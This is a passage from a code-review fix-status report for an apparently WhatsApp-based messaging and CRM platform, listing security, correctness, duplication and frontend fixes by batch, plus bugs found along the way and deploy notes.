| `myTransfers` in `stores/transfers.ts` | Always empty, unused |

---

# Part 7: Fix status

All work is on branch `fix/code-review-2026-12-01`. It was built in batches, each in its own worktree, and merged after its tests passed:

| Batch | Area |
|---|---|
| A | identity and access |
| B | inbound webhooks, SSO, secrets |
| C | automation engine |
| D | event delivery |
| E | calling |
| F | campaigns |
| G1 | frontend bugs and shared list state |
| G2 | frontend formatting, types and RTL |
| H | the shared messaging service |
| I | contacts, events, visibility and transfers |
| J | chatbot |
| K | dates and filters |
| L | flow preview |
| M | translations |
| N | remaining follow-ups |
| O | audit writes in the change's transaction |

**Status key.** **Fixed** means the problem is gone and a test covers it. **Fixed (different approach)** means the result is what the entry asks for, built differently from the recommendation; the note says how.

## Security

| ID | Status | Batch | Notes |
|---|---|---|---|
| SEC-01 | Fixed | B | Every POST needs a valid `X-Hub-Signature-256`. Every change is checked against its account's secret, falling back to `whatsapp.app_secret`. Inbound work runs in a bounded, keyed worker pool. |
| SEC-02 | Fixed | B, N | The org travels in the SSO state. Only that org's members are matched, super admins are never signed in by SSO, and `email_verified` is honoured. Microsoft has an optional tenant ID, checked against `tid`. |
| SEC-03 | Fixed | A | Tokens carry `typ`. Refresh needs `typ=refresh` and a live JTI, and WS tokens are single-use. |
| SEC-04 | Fixed | A, I | A session check on each request covers active status and membership, and refresh and switch-org check them too. Deactivation revokes refresh tokens and closes open sockets. |
| SEC-05 | Fixed | B | Header media is fetched through `safehttp`, with a timeout, a size cap and a type allowlist. |
| SEC-06 | Fixed | A | Real panic recovery wraps the whole handler. |
| SEC-07 | Fixed | A | Joining an org needs an invite token: hashed, expiring, revocable, with limited uses. `ListOrganizations` is limited to the caller's own memberships. |
| SEC-08 | Fixed | A | Removal checks for the last admin, releases the member's work, revokes their API keys and disconnects their sockets. |
| SEC-09 | Fixed | A | An API key always acts in its own org. |
| SEC-10 | Fixed | A, N | Only super admins edit super admins. Admins send one-time reset links instead of setting passwords. Another user's email change is confirmed through a link, by email when SMTP is configured and shown to the admin otherwise. |
| SEC-11 | Fixed | I | `AssignAgentTransfer` needs `transfers:write` and goes through `transfers.Service`. |
| SEC-12 | Fixed | A | No self-escalation, no granting permissions you don't hold, and last-admin guards on every role path. |
| SEC-13 | Fixed | A | Role, active and super-admin changes clear the cache. The middleware reads the live super-admin flag. |
| SEC-14 | Fixed | E, H | Call controls are scoped to the org. The call-permission request is scoped to the caller and goes through the messaging service. |
| SEC-15 | Fixed | I | One visibility rule (`contactquery`) applies on every listed endpoint. `GetMessages` and `ServeMedia` now check permissions. |
| SEC-16 | Fixed | I | `internal/membership` validates assignee and team IDs on every assign path. |
| SEC-17 | Fixed | F | `UpdateCampaign` checks the template and account belong to the org and scopes its reload. |
| SEC-18 | Fixed | B, N | `phone_id` is globally unique among live accounts. Meta must confirm the token can read the number before an account is saved. |
| SEC-19 | Fixed | A | The client IP comes from the trusted hop of `X-Forwarded-For`, and the counter increment and expiry are atomic. |
| SEC-20 | Fixed | J | goja runs with a 3s interrupt, a stack limit and a concurrency cap. Response bodies are capped. |
| SEC-21 | Fixed | L | The preview evaluates expressions on the server with the runtime's expr-lang environment. There is no `new Function` or `eval` left in `frontend/src`. |
| SEC-22 | Fixed | J | `safehttp.Request.Render()` escapes each part (URL, headers, body) for every templated outbound call. |
| SEC-23 | Fixed | J | The Gemini key goes in the `x-goog-api-key` header, and errors carry no URL. |
| SEC-24 | Fixed | B | CGNAT, NAT64, `0/8` and the other special ranges are blocked, and only global unicast addresses are allowed. |
| SEC-25 | Fixed | B | The SSO state is bound to an HttpOnly cookie, and provider calls go through `safehttp` with deadlines. |
| SEC-26 | Fixed (different approach) | E, I | Audio files are named `ivr_<org>_<uuid>` rather than sorted into per-org folders, and the server only serves a file to the org it belongs to. Hold music and ringback settings are validated too. |
| SEC-27 | Fixed | B, J | Production refuses to start without an encryption key. Existing secrets are encrypted on start, now including AI keys and outgoing webhook secrets. |
| SEC-28 | Fixed | I, N | Broadcasts carry IDs only. The hub filters any payload that has a `contact_id` by visibility. Transfer updates come from the relay. |
| SEC-29 | Fixed | A | — |
| SEC-30 | Fixed | A | — |
| SEC-31 | Fixed | B | — |
| SEC-32 | Fixed | A | Public routes come from the route table. |
| SEC-33 | Fixed | B, D | Bounded pools replace the goroutine per message and per event. |
| SEC-34 | Fixed | A, I, N, O | Every audited change writes its audit row in its own transaction: `logAuditTx`, with services built on the handler's transaction. A failed audit write rolls the change back. `logAudit` is deleted. The contact-import summary is the one exception, because each imported row commits on its own by design. |

## Backend correctness

| ID | Status | Batch | Notes |
|---|---|---|---|
| COR-01 | Fixed | C, I, J | Origin travels on `context.Context`, and `PublishTx` stamps it. Covers tasks, deals, conversations, team handoffs and chatbot CRM actions. |
| COR-02 | Fixed | H | The reply window uses `last_inbound_at`. |
| COR-03 | Fixed | F | Start and retry are conditional updates. Each recipient is claimed `pending → sending → sent/failed` in one transaction. Interrupted sends are not resent. |
| COR-04 | Fixed | J | Unique message-ID and one-active-session indexes, plus a per-contact Redis lock. If Redis is unavailable, processing continues and the indexes still prevent doubles. |
| COR-05 | Fixed | D | Per-sink delivery rows, with retry, backoff and parking. Sinks are idempotent on the event ID. |
| COR-06 | Fixed | C | Includes `contact.created` `source`, found along the way. |
| COR-07 | Fixed | C | — |
| COR-08 | Fixed | C | — |
| COR-09 | Fixed | C | — |
| COR-10 | Fixed | C | — |
| COR-11 | Fixed | J | `Resolve` is transactional, and the duplicate publishes are gone. |
| COR-12 | Fixed | K | `schedule.DateRange` parses in the org's calendar, and day boundaries are DST-correct. |
| COR-13 | Fixed | E | — |
| COR-14 | Fixed | E | — |
| COR-15 | Fixed | E, N | Max duration is enforced and an idle sweep runs. If the agent's audio never arrives, the transfer is re-offered. |
| COR-16 | Fixed | C | Dry runs run in a transaction that is always rolled back. |
| COR-17 | Fixed | F, N | The rollback is conditional too. |
| COR-18 | Fixed | H | — |
| COR-19 | Fixed | D | Each webhook endpoint is its own delivery lane. |
| COR-20 | Fixed | J | — |
| COR-21 | Fixed | J | — |
| COR-22 | Fixed | J | — |
| COR-23 | Fixed | H | — |
| COR-24 | Fixed | H | — |
| COR-25 | Fixed | H | — |
| COR-26 | Fixed | H | — |
| COR-27 | Fixed | J | — |
| COR-28 | Fixed | J | — |
| COR-29 | Fixed | I, J | — |
| COR-30 | Fixed | I | `contacts.Mutator` locks the row and compares tags case-insensitively. |
| COR-31 | Fixed | I | — |
| COR-32 | Fixed | H | — |
| COR-33 | Fixed (different approach) | H | The row is inserted as pending before the send, because status webhooks need it to exist. After Meta accepts, status, contact, conversation and `message.sent` commit in one transaction. A send Meta rejected is never announced as sent. |
| COR-34 | Fixed | H | — |
| COR-35 | Fixed | H | — |
| COR-36 | Fixed | F, I | One `queue.GroupConsumer`, with periodic `XAUTOCLAIM`, used by both consumers. |
| COR-37 | Fixed | H | — |
| COR-38 | Fixed | D | `LISTEN/NOTIFY` with a fallback poll. The poll runs silently. |

## Backend duplication

| ID | Status | Batch | Notes |
|---|---|---|---|
| DUP-01 | Fixed | H | Every send path goes through `messaging.Service`. |
| DUP-02 | Fixed | H | `RecordInbound` and `RecordEcho` share one recorder. |
| DUP-03 | Fixed | H | `contactutil` is deleted. `Resolve`/`Lookup` apply the org's country code. |
| DUP-04 | Fixed | I, N, final | Services publish inside the transaction. The only after-commit publish left is `custom_action.executed`: it records a change in an outside system, so there is no transaction for it to join. |
| DUP-05 | Fixed | I | `contacts.Mutator` handles tags and owner. `customfields.Set` emits the field events. |
| DUP-06 | Fixed | J, final | `crmcontext` is the one namespace. `ContactNamespace` serves a campaign's batch of contacts. `templating.Walk` is the one path walker. The missing-variable policy is explicit. |
| DUP-07 | Fixed | J | One `safehttp.Request` builder for templated calls. Header media and SSO make untemplated calls through the `safehttp` client. |
| DUP-08 | Fixed | I | `contactquery.Scope`/`UsersWhoCanSee` with a parity test. |
| DUP-09 | Fixed | K, N | Widget and deal-board contact filters compile through `contactquery`. The board has a UI for it. |
| DUP-10 | Fixed | K | — |
| DUP-11 | Fixed | J | The `chatbot.Sessions` service plus one `chatbot_idle` job. |
| DUP-12 | Fixed | I, J | Transfer create, assign and expire live in `transfers.Service`. There is one in-flight cleanup path. |
| DUP-13 | Fixed (different approach) | I, N | Transfer and campaign updates come from the relay, and the campaign Redis pub/sub is deleted. Message bubbles are still broadcast directly, because the inbox renders them from the payload; those broadcasts are filtered by visibility. |
| DUP-14 | Fixed | C | — |
| DUP-15 | Fixed | L | — |
| DUP-16 | Fixed | L | — |
| DUP-17 | Fixed (review's minimum) | L, J | Shared `contactquery.MatchesContact`. Chatbot CRM actions carry an Origin. Merging the three executors into one is left as the long-term option the review raised. |
| DUP-18 | Fixed (different approach) | C | The backend serves the catalog. The frontend keeps a copy that a test checks against it, rather than rendering from the API. |
| DUP-19 | Fixed | C | Retryable failures are retried, never for a send. |
| DUP-20 | Fixed | L | — |

## Frontend

| ID | Status | Batch | Notes |
|---|---|---|---|
| FE-01 to FE-16 | Fixed | G1 | — |
| FED-01 | Fixed | G1 | — |
| FED-02 | Fixed | G2 | — |
| FED-03 | Fixed | G2, N | — |
| FED-04 | Fixed | G1, G2 | — |
| FED-05 | Fixed | G1 | — |
| FED-06 | Fixed | G1 | — |
| FED-07 | Fixed | G1 | — |
| FED-08 | Fixed | G2 | — |
| FED-09 | Fixed | G2 | — |
| FED-10 | Fixed | G2 | — |
| I18N-01 | Fixed | G2 | `dir` is set at load and on every locale switch. |
| I18N-02 | Fixed | G2 | About 607 physical classes converted, and directional icons mirror in RTL. |
| I18N-03 | Fixed | M, N | All six locales have the same key set. |
| I18N-04 | Fixed | G2, N | The eslint `no-raw-text` rule is on, with 0 hits. |

## Plan fix-first items (Part 5)

- **Fixed in this pass:** X4, X9 (outbound escaping), X12 (header media), S8 (membership removal) and S9 (broadcast visibility).

## Problems found and fixed along the way

- **BSUID lookups:** they queried a `bsuid` column that doesn't exist (`bs_uid`), so marketing opt-outs sent with only a BSUID were dropped and BSUIDs were never saved.
- **WhatsApp account names:** unique across all organizations instead of per organization, and templates keyed by account name could collide across orgs.
- **Org date-format presets:** they ignored the chosen order of day, month and year.
- **Audit catalog:** invites were missing from it.
- **Inbox:** empty `try` blocks and a deep watcher that did no work.
- **Translations:** broken placeholders and escapes in older translations (ar, hi, pt, es).
- **Flaky test:** the WhatsApp account test failed on repeated runs because fixed account names collided with the unique name index.
- **Due-today test:** it failed whenever the suite ran after 23:30 UTC.
- **CI:** tests now run with a timeout above the handlers package's run time. There is a race-detector job, and frontend lint, type check, tests and build now run in CI.

## Deploy notes

- **Sessions:** everyone signs in again (token `typ`).
- **Registration:** `/register?org=` links stop working; use invites.
- **Webhooks:** they need an app secret, on the account or `whatsapp.app_secret`. The account page warns when one is missing.
- **Encryption key:** production needs `app.encryption_key`. Existing secrets are encrypted on the next start.
- **Duplicate data:** duplicate phone IDs, duplicate message IDs and duplicate active sessions are logged at startup, and the matching unique index waits until they're cleaned up.
- **New settings:** the optional `[smtp]` section and `rate_limit.trusted_proxy_hops`.
- **Upgrade order:** upgrade the API server and the workers together, because campaign progress moved from Redis pub/sub to the outbox.
- **Stricter API:** call-log and campaign lists return 400 on an unreadable date. `PUT /api/users/{id}` refuses `password`.
